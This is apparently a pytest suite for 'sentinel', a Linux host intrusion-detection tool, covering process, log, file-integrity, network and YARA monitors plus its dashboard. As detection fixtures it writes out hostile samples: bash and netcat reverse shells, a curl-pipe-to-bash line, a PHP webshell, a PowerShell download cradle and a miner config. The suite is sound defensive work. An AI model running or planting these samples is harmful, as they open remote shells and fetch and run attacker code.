import os
import subprocess
import sys
import time

import pytest

from sentinel.alerts import Alert, AlertManager
from sentinel.audit import sshd_effective
from sentinel.config import load_config
from sentinel.firewall import generate_nftables
from sentinel.monitors.base import Context
from sentinel.monitors.fim import FileIntegrityMonitor
from sentinel.monitors.ids import Detector, shannon_entropy
from sentinel.monitors.logwatch import LogTail, LogWatcher
from sentinel.monitors.process import ProcessMonitor
from sentinel.response import Responder
from sentinel.threatintel import ThreatIntel, parse_list


@pytest.fixture
def cfg(tmp_path):
    p = tmp_path / "c.yaml"
    p.write_text(f"state_dir: {tmp_path}/state\nalerts: {{console: false}}\n")
    return load_config(str(p))


@pytest.fixture
def ctx(cfg):
    sink = []
    intel = ThreatIntel({})
    c = Context(cfg, lambda a: sink.append(a) or True, intel, Responder(cfg["response"], cfg["state_dir"]))
    c.sink = sink
    return c


def test_alert_dedup_and_severity_filter(cfg):
    am = AlertManager({**cfg["alerts"], "min_severity": "medium"})
    assert not am.emit(Alert("low", "t", "x"))
    assert am.emit(Alert("high", "t", "x", indicators={"ip": "1.2.3.4"}))
    assert not am.emit(Alert("high", "t", "x", indicators={"ip": "1.2.3.4"}))  # deduped
    assert am.emit(Alert("high", "t", "x", indicators={"ip": "5.6.7.8"}))
    with pytest.raises(ValueError):
        Alert("bogus", "t", "x")


def test_threat_intel_parsing_and_cidr():
    ips, nets = parse_list(["# comment", "1.2.3.4", "10.0.0.0/8 ; spamhaus", "bad", "2001:db8::/32", "5.5.5.5/32"])
    assert ips == {"1.2.3.4", "5.5.5.5"} and len(nets) == 2
    ti = ThreatIntel({})
    ti._ips, ti._nets = ips, nets
    assert ti.is_malicious("10.9.8.7") and ti.is_malicious("2001:db8::1") and not ti.is_malicious("8.8.8.8")


def test_fim_detects_create_modify_delete_and_suid(tmp_path, cfg, ctx):
    watch = tmp_path / "watch"
    watch.mkdir()
    (watch / "a.conf").write_text("one")
    (watch / "b.conf").write_text("two")
    fim = FileIntegrityMonitor({**cfg["monitors"]["fim"], "paths": [str(watch)]}, ctx)
    fim.setup()
    (watch / "a.conf").write_text("changed")
    (watch / "b.conf").unlink()
    (watch / "evil").write_text("x")
    os.chmod(watch / "evil", 0o4755)
    alerts = {a.title: a for a in fim.check()}
    assert set(alerts) == {"File created", "File deleted", "File modified"}
    assert alerts["File created"].severity == "critical"  # new SUID
    assert list(fim.check()) == []  # baseline rolled forward


def test_process_analyze(cfg, ctx):
    pm = ProcessMonitor(cfg["monitors"]["process"], ctx)
    rs = pm.analyze({"name": "bash", "exe": "/bin/bash", "cmdline": ["bash", "-i", ">&", "/dev/tcp/1.2.3.4/4444"]})
    assert rs and rs[0][0] == "critical"
    rs = pm.analyze({"name": "xmrig", "exe": "/tmp/xmrig", "cmdline": ["/tmp/xmrig"]})
    assert {t for _, t, _ in rs} == {"Suspicious tool running", "Process executing from temp/world-writable dir"}
    assert pm.analyze({"name": "sshd", "exe": "/usr/sbin/sshd", "cmdline": ["sshd", "-D"]}) == []
    assert pm.analyze({"name": "x", "exe": "/usr/bin/x", "cmdline": ["curl http://e.vil/a.sh | bash"]})


def test_process_monitor_detects_real_tmp_process(tmp_path, cfg, ctx):
    exe = "/tmp/sentinel_test_sleep"
    subprocess.run(["cp", "/bin/sleep", exe], check=True)
    proc = subprocess.Popen([exe, "30"])
    try:
        time.sleep(0.3)
        pm = ProcessMonitor(cfg["monitors"]["process"], ctx)
        alerts = [a for a in pm.check() if a.indicators.get("pid") == proc.pid]
        assert any("temp" in a.title for a in alerts)
    finally:
        proc.kill()
        os.remove(exe)


def test_logwatch_bruteforce_then_success(cfg, ctx):
    lw = LogWatcher(cfg["monitors"]["logwatch"], ctx)
    line = "Nov 27 sshd[1]: Failed password for invalid user admin from 203.0.113.9 port 2222 ssh2"
    out = []
    for i in range(5):
        out += list(lw.process_line(line, now=1000 + i))
    assert len(out) == 1 and out[0].title == "SSH brute force detected" and out[0].indicators["ip"] == "203.0.113.9"
    ok = list(lw.process_line("sshd[1]: Accepted password for admin from 203.0.113.9 port 2 ssh2", now=1010))
    assert ok[0].severity == "critical"
    assert list(lw.process_line("useradd[42]: new user: name=backdoor, UID=1001"))[0].severity == "high"


def test_logtail_follows_rotation(tmp_path):
    f = tmp_path / "auth.log"
    f.write_text("old\n")
    t = LogTail(str(f))
    with open(f, "a") as fh:
        fh.write("new1\n")
    assert t.read() == ["new1\n"]
    f.rename(tmp_path / "auth.log.1")
    f.write_text("rotated\n")
    assert t.read() == ["rotated\n"]


def test_ids_detector():
    d = Detector({"portscan_ports": 10, "portscan_window": 5, "synflood_rate": 50})
    alerts = []
    for port in range(1, 11):
        alerts += d.tcp("198.51.100.7", port, "S", now=100.0 + port * 0.01)
    assert any(a.title == "Port scan detected" for a in alerts)
    flood = []
    for i in range(60):
        flood += d.tcp("198.51.100.8", 80, "S", now=200.0 + i * 0.005)
    assert any(a.title == "SYN flood" for a in flood)
    assert d.tcp("1.1.1.1", 80, "FPU", 1.0)[0].title == "Stealth XMAS scan packet"
    assert d.arp("192.168.1.1", "aa:aa:aa:aa:aa:aa") == []
    assert d.arp("192.168.1.1", "bb:bb:bb:bb:bb:bb")[0].severity == "critical"
    assert d.dns("10.0.0.2", "www.google.com.") == []
    assert d.dns("10.0.0.2", "aGVsbG8gd29ybGQgdGhpcyBpcyBleGZpbA9xZ3.evil-c2.com.")
    assert shannon_entropy("aaaa") == 0.0


def test_responder_dry_run_and_whitelist(cfg):
    r = Responder({**cfg["response"], "enabled": True, "dry_run": True,
                   "whitelist": ["10.0.0.0/8"]}, cfg["state_dir"])
    assert not r.block_ip("127.0.0.1") and not r.block_ip("10.1.2.3") and not r.block_ip("not-an-ip")
    assert r.block_ip("203.0.113.50")
    assert r.list_blocks() == {}  # dry-run doesn't persist
    r.handle(Alert("high", "t", "x", indicators={"ip": "203.0.113.51"}))  # no exception


def test_sshd_parse_first_wins():
    o = sshd_effective("PermitRootLogin no\nPermitRootLogin yes\n# PasswordAuthentication no\nMatch User x\n"
                       "PasswordAuthentication no\n")
    assert o["permitrootlogin"] == "no" and "passwordauthentication" not in o


def test_firewall_ruleset_valid_shape():
    rules = generate_nftables([22, 443, 80], [51820], trusted=["192.168.1.0/24"])
    assert "policy drop" in rules and "tcp dport { 80, 443 }" in rules and "udp dport { 51820 }" in rules
    assert "@ssh_abusers" in rules and rules.count("{") == rules.count("}")


def test_cli_smoke(tmp_path):
    env = {**os.environ, "HOME": str(tmp_path)}
    for args in (["audit", "--json"], ["firewall", "--tcp", "22", "443"], ["block", "list"], ["alerts"]):
        r = subprocess.run([sys.executable, "-m", "sentinel", *args], capture_output=True, text=True, env=env)
        assert r.returncode in (0, 1), (args, r.stderr)


# ---------------- YARA ----------------
EICAR = r"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
SAMPLES = {
    "eicar.com": EICAR,
    "shell.php": "<?php if(isset($_POST['c'])) { system($_POST['c']); } ?>",
    "rev.sh": "#!/bin/sh\nbash -i >& /dev/tcp/10.0.0.5/4444 0>&1\n",
    "miner.json": '{"url": "stratum+tcp://pool.example:3333", "donate-level": 1, "algo": "randomx"}',
    "drop.ps1": "IEX (New-Object Net.WebClient).DownloadString('http://x/a.ps1')",
    "README.txt": "Ransom notes say 'decrypt' and 'bitcoin' but this is benign documentation.",
    "clean.py": "print('hello world')\n",
}


@pytest.fixture
def samples(tmp_path):
    d = tmp_path / "samples"
    d.mkdir()
    for name, body in SAMPLES.items():
        (d / name).write_text(body)
    return d


def test_yara_detects_samples_and_ignores_clean(samples):
    pytest.importorskip("yara")
    from sentinel.yarascan import YaraScanner
    hits = {os.path.basename(m.target): m.rule for m in YaraScanner().scan_path(str(samples))}
    assert hits == {"eicar.com": "EICAR_Test_File", "shell.php": "PHP_Webshell_Generic",
                    "rev.sh": "Shell_Reverse_Shell_Script", "miner.json": "Coinminer_XMRig_Like",
                    "drop.ps1": "PowerShell_Download_Cradle"}


def test_yara_bad_rule_file_is_skipped(tmp_path, samples):
    pytest.importorskip("yara")
    from sentinel.yarascan import YaraScanner
    (tmp_path / "broken.yar").write_text("rule broken { condition: nope( }")
    (tmp_path / "mine.yar").write_text('rule Custom_Marker { meta: severity = "low" strings: $a = "hello world" condition: $a }')
    hits = [m for m in YaraScanner([str(tmp_path)]).scan_path(str(samples)) if m.rule == "Custom_Marker"]
    assert len(hits) == 1 and hits[0].severity == "low"


def test_yara_monitor_only_rescans_changed_files(cfg, ctx, samples):
    pytest.importorskip("yara")
    from sentinel.monitors.yaramon import YaraMonitor
    mon = YaraMonitor({**cfg["monitors"]["yara"], "paths": [str(samples)], "scan_processes": False}, ctx)
    mon.setup()
    first = list(mon.check())
    assert len(first) == 5 and all(a.indicators.get("path") for a in first)
    assert list(mon.check()) == []
    (samples / "new.sh").write_text("nc -e /bin/sh 1.2.3.4 9001")
    assert [a.details["description"] for a in mon.check()]


def test_responder_quarantines_yara_hits(tmp_path, cfg, samples):
    r = Responder({**cfg["response"], "enabled": True, "dry_run": False, "quarantine_malware": True,
                   "quarantine_dir": str(tmp_path / "q")}, cfg["state_dir"])
    target = samples / "shell.php"
    r.handle(Alert("critical", "yara", "Malware signature: x", {"yara": True}, {"path": str(target)}))
    assert not target.exists() and len(list((tmp_path / "q").glob("*.quarantine"))) == 1


# ---------------- dashboard ----------------
@pytest.fixture
def dash(cfg):
    import json as _json
    import threading
    import urllib.request
    from http.server import ThreadingHTTPServer
    from sentinel.dashboard import DashboardState, make_handler
    with open(cfg["alerts"]["jsonl_path"], "w") as fh:
        fh.write(_json.dumps(Alert("high", "ids", "Port scan detected", {}, {"ip": "198.51.100.9"}).to_dict()) + "\n")
        fh.write("not json\n")
    st = DashboardState(cfg)
    srv = ThreadingHTTPServer(("127.0.0.1", 0), make_handler(st))
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{srv.server_address[1]}"

    def call(path, body=None, token=st.token):
        req = urllib.request.Request(base + path, data=None if body is None else _json.dumps(body).encode(),
                                     headers={"X-Sentinel-Token": token} if token else {})
        try:
            with urllib.request.urlopen(req) as r:
                return r.status, r.headers, r.read()
        except urllib.error.HTTPError as e:
            return e.code, e.headers, e.read()
    yield call
    srv.shutdown()


def test_dashboard_auth_and_api(dash):
    import json as _json
    code, headers, body = dash("/", token=None)
    assert code == 200 and b"Sentinel" in body and "frame-ancestors 'none'" in headers["Content-Security-Policy"]
    assert dash("/api/status", token=None)[0] == 401
    assert dash("/api/status", token="wrong")[0] == 401
    alerts = _json.loads(dash("/api/alerts")[2])
    assert len(alerts) == 1 and alerts[0]["indicators"]["ip"] == "198.51.100.9"
    assert _json.loads(dash("/api/block", {"ip": "127.0.0.1"})[2])["ok"] is False
    assert _json.loads(dash("/api/block", {"ip": "203.0.113.4", "ttl": 60})[2]) == {"ok": True, "dry_run": True}
    assert _json.loads(dash("/api/status")[2])["engine_running"] is False


def test_dashboard_never_uses_innerhtml():
    from sentinel.dashboard import INDEX
    assert "innerHTML" not in INDEX.read_text()


@pytest.mark.skipif(not __import__("shutil").which("nft") or os.geteuid() != 0, reason="needs nft + root")
def test_nft_scripts_pass_nft_check():
    from sentinel.response import NFT_SETUP_SCRIPT
    for script in (NFT_SETUP_SCRIPT, generate_nftables([22, 443], [53])):
        r = subprocess.run(["nft", "-c", "-f", "-"], input=script, capture_output=True, text=True)
        assert r.returncode == 0, r.stderr


def test_ufw_detected_from_config_without_root(tmp_path, monkeypatch):
    from sentinel import audit
    files = {"/etc/ufw/ufw.conf": "ENABLED=yes\n", "/etc/default/ufw": 'DEFAULT_INPUT_POLICY="DROP"\n'}
    monkeypatch.setattr(audit.platform, "system", lambda: "Linux")
    monkeypatch.setattr(audit.shutil, "which", lambda n: "/usr/sbin/ufw" if n == "ufw" else None)
    monkeypatch.setattr(audit, "_read", lambda p: files.get(p))
    assert audit.check_firewall()[0].status == audit.PASS
    files["/etc/default/ufw"] = 'DEFAULT_INPUT_POLICY="ACCEPT"\n'
    assert audit.check_firewall()[0].status == audit.WARN


# ---------------- desktop app ----------------
def test_desktop_resolves_token_and_url(tmp_path, monkeypatch):
    from sentinel import desktop
    state = tmp_path / "state"
    state.mkdir()
    (state / "dashboard_token").write_text("tok123\n")
    cfgp = tmp_path / "c.yaml"
    cfgp.write_text(f"state_dir: {state}\ndashboard: {{host: 0.0.0.0, port: 9999}}\n")
    host, port, token, hint = desktop.resolve_target(str(cfgp))
    assert (host, port, token, hint) == ("127.0.0.1", 9999, "tok123", "")
    assert desktop.dashboard_url(host, port, token) == "http://127.0.0.1:9999/#token=tok123"
    assert desktop.dashboard_url("::1", 1, None) == "http://[::1]:1/"


@pytest.mark.skipif(os.geteuid() == 0, reason="root can read any file")
def test_desktop_hint_when_token_unreadable(tmp_path, monkeypatch):
    from sentinel import desktop
    tok = tmp_path / "dashboard_token"
    tok.write_text("x")
    tok.chmod(0)
    monkeypatch.setattr(desktop, "TOKEN_CANDIDATES", [str(tok)])
    _, _, token, hint = desktop.resolve_target(str(tmp_path / "missing.yaml"))
    assert token is None and "usermod -aG sentinel" in hint


def test_desktop_waiting_detection():
    from sentinel import desktop
    import socket as _s
    srv = _s.socket()
    srv.bind(("127.0.0.1", 0))
    srv.listen()
    port = srv.getsockname()[1]
    assert desktop.is_up("127.0.0.1", port)
    srv.close()
    assert not desktop.is_up("127.0.0.1", port)


def test_deb_build_script(tmp_path):
    import shutil as _sh
    if not _sh.which("dpkg-deb"):
        pytest.skip("dpkg-deb not available")
    root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    r = subprocess.run(["bash", os.path.join(root, "packaging", "build-deb.sh")], capture_output=True, text=True)
    assert r.returncode == 0, r.stderr
    deb = r.stdout.strip().split("Built ")[-1].split(" (")[0]
    listing = subprocess.run(["dpkg-deb", "--contents", deb], capture_output=True, text=True).stdout
    for path in ("./usr/bin/sentinel", "./usr/lib/sentinel/sentinel/web/index.html",
                 "./usr/lib/sentinel/sentinel/rules/sentinel_core.yar", "./usr/lib/systemd/system/sentinel.service",
                 "./usr/share/applications/io.github.athifuturelabs.Sentinel.desktop", "./etc/sentinel/config.yaml"):
        assert path in listing, path
    assert "__pycache__" not in listing


def test_deleted_binary_after_package_update_is_not_critical(cfg, ctx, tmp_path, monkeypatch):
    pm = ProcessMonitor(cfg["monitors"]["process"], ctx)
    # upgraded in place: new copy exists at the same system path
    assert pm.replaced_by_update("/usr/bin/env")
    upd = pm.analyze({"name": "ibus-x11", "exe": "/usr/bin/env", "cmdline": [], "exe_deleted": True,
                      "exe_replaced": True})
    assert upd == [("info", "Process running outdated binary (restart after update)", {"exe": "/usr/bin/env"})]
    # truly fileless: memfd, vanished files, temp dirs
    for path in ("/memfd:payload", "/usr/bin/definitely-not-here-xyz", "/tmp/x"):
        assert not pm.replaced_by_update(path)
    sev = pm.analyze({"name": "x", "exe": "/memfd:payload", "cmdline": [], "exe_deleted": True,
                      "exe_replaced": False})
    assert sev[0][0] == "critical"


def test_real_upgraded_process_detected_as_outdated(cfg, ctx, tmp_path):
    """Run a copy from a system-like path, replace the file, and check the live classification."""
    import shutil as _sh
    pm = ProcessMonitor(cfg["monitors"]["process"], ctx)
    d = "/opt/sentinel-test-upgrade"
    os.makedirs(d, exist_ok=True)
    exe = os.path.join(d, "svc")
    _sh.copy("/bin/sleep", exe)
    proc = subprocess.Popen([exe, "30"])
    try:
        time.sleep(0.3)
        os.remove(exe)
        _sh.copy("/bin/sleep", exe)          # what dpkg does: unlink + new file
        alerts = [a for a in pm.check() if a.indicators.get("pid") == proc.pid]
        assert [a.severity for a in alerts] == ["info"], [(a.severity, a.title) for a in alerts]
        os.remove(exe)                        # now gone for good -> fileless
        pm2 = ProcessMonitor(cfg["monitors"]["process"], ctx)
        alerts = [a for a in pm2.check() if a.indicators.get("pid") == proc.pid]
        assert [a.severity for a in alerts] == ["critical"]
    finally:
        proc.kill()
        _sh.rmtree(d, ignore_errors=True)


# ---------------- trusted programs ----------------
def _pm(cfg, ctx, trusted):
    return ProcessMonitor({**cfg["monitors"]["process"], "trusted": trusted}, ctx)


def test_trusted_rules_matching(cfg, ctx, tmp_path):
    import getpass
    me = getpass.getuser()
    d = tmp_path / ".mount_NextclAB12" / "usr" / "bin"
    d.mkdir(parents=True)
    exe = d / "nextcloud"
    exe.write_text("x")
    exe.chmod(0o755)
    glob_ = str(tmp_path) + "/.mount_Nextcl*/usr/bin/nextcloud"
    info = {"exe": str(exe), "name": "AppRun", "username": me}
    assert _pm(cfg, ctx, [glob_]).trusted_rule(info) == glob_
    assert _pm(cfg, ctx, [{"exe": glob_, "user": me}]).trusted_rule(info)
    assert not _pm(cfg, ctx, [{"exe": glob_, "user": "someone-else"}]).trusted_rule(info)
    assert not _pm(cfg, ctx, [{"exe": glob_, "name": "other"}]).trusted_rule(info)
    assert not _pm(cfg, ctx, [glob_.lower()]).trusted_rule(info)          # case-sensitive
    exe.chmod(0o777)                                                       # tamperable -> not trusted
    assert not _pm(cfg, ctx, [glob_]).trusted_rule(info)
    bad = _pm(cfg, ctx, ["relative/path", 42, {"user": "x"}, glob_])     # bad rules skipped, good kept
    assert [r["exe"] for r in bad.trusted] == [glob_]


def test_trusted_skips_noise_but_not_reverse_shells(cfg, ctx):
    pm = _pm(cfg, ctx, [])
    base = {"name": "nc", "exe": "/tmp/app/nc", "cmdline": ["nc", "-l"]}
    assert len(pm.analyze(base)) == 2                                     # tool name + temp dir
    assert pm.analyze({**base, "trusted": True}) == []
    shell = {**base, "cmdline": ["bash", "-i", ">&", "/dev/tcp/1.2.3.4/4444"], "trusted": True}
    assert [f[0] for f in pm.analyze(shell)] == ["critical"]


def test_trusted_live_process(cfg, ctx):
    import getpass
    import shutil as _sh
    d = "/tmp/appimage_extracted_test1234/usr/bin"
    os.makedirs(d, exist_ok=True)
    exe = os.path.join(d, "coolwsd")
    _sh.copy("/bin/sleep", exe)
    os.chmod(exe, 0o755)
    proc = subprocess.Popen([exe, "30"])
    try:
        time.sleep(0.3)
        rule = {"exe": "/tmp/appimage_extracted_*/usr/bin/coolwsd", "user": getpass.getuser()}
        hits = [a for a in _pm(cfg, ctx, [rule]).check() if a.indicators.get("pid") == proc.pid]
        assert hits == []
        hits = [a for a in _pm(cfg, ctx, []).check() if a.indicators.get("pid") == proc.pid]
        assert [a.title for a in hits] == ["Process executing from temp/world-writable dir"]
        assert hits[0].details["exe"] == exe                                # original case kept
    finally:
        proc.kill()
        _sh.rmtree("/tmp/appimage_extracted_test1234", ignore_errors=True)


def test_trusted_file_checked_in_process_namespace(cfg, ctx, tmp_path):
    """The exe path may not exist outside the process (snap/container private /tmp)."""
    pm = _pm(cfg, ctx, [])
    me = os.getpid()
    real = os.readlink(f"/proc/{me}/exe")
    assert pm._exe_file_safe(real, None, me) == pm._exe_file_safe(real, None)   # same view for us
    # a path that only resolves via /proc/<pid>/root
    assert pm._exe_file_safe("/does/not/exist", None, me) is False
